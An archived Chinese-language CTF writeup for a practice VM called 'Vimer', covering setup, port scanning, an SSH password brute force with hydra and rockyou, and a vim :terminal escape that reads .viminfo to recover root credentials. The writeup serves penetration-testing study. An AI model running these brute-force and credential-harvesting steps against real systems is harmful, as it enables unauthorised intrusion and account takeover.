---
title: 群友靶机之Vimer
author: cyl-love
blog_name: cyl 的知识库
blog_url: https://cyl-love.github.io/
source_url: https://cyl-love.github.io/posts/60187.html
published_at: '2025-12-24'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: Web 安全、CTF 与渗透测试学习笔记
license: 版权归原作者所有
content_hash: sha256:0062f8631422775c545a5cfbe0a48802217fd05c353a513febbbacf36a317cf0
---

> **原文标题**：群友靶机之Vimer
> **作者 / 博客**：cyl-love（[cyl 的知识库](https://cyl-love.github.io/)）
> **原文链接**：<https://cyl-love.github.io/posts/60187.html>
> **发布日期**：2025-12-24 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

获取靶机地址：https://maze-sec.com/

QQ群：`660930334`

# 配置：

```mysql
靶机用VirtualBox制作，VMware导入可能网卡不兼容
用户:todd 密码:qq660930334
1. 启动虚拟机时按`e`键进入GRUB编辑模式
2. 修改启动参数：将`ro`改为`rw single init=/bin/bash`
3. 按Ctrl+X启动进入单用户模式
vim /etc/network/interfaces
allow-hotplug ens33
iface ens33 inet dhcp

ip link set ens33 up
dhclient ens33
reboot -f
```

# 端口扫描

![image-20251219105429862](./images/01.webp)

```
22,80,113端口，113端口泄露了vim用户名，先尝试爆破ssh，再去看看80端口
```

# 80端口探测

![image-20251219105644347](./images/02.webp)

![image-20251219105653719](./images/03.webp)

```
是一个vim，没有什么特别的东西
```

# 爆破获得用户账号密码

```
hydra -l vim -P /usr/share/wordlists/rockyou.txt 192.168.44.151 ssh
vim/000001
```

# ssh连接

```
ssh vim@192.168.44.151
```

![image-20251219105823021](./images/04.webp)

```
在vim当中 :version可以看到版本信息和能使用的命令
```

![image-20251219105915701](./images/05.webp)

```
发现可以:terminal执行命令
:terminal ls -la
查看vim的配置信息
:terminal cat .viminfo
```

![image-20251219111620018](./images/06.webp)

![image-20251219111634299](./images/07.webp)

```
获得账号密码 root/xxxxoooo
```

![image-20251219111728324](./images/08.webp)

# 总结

```
113端口信息泄露用户名，爆破密码，vim配置可以执行命令有配置信息，泄露root账号密码
```
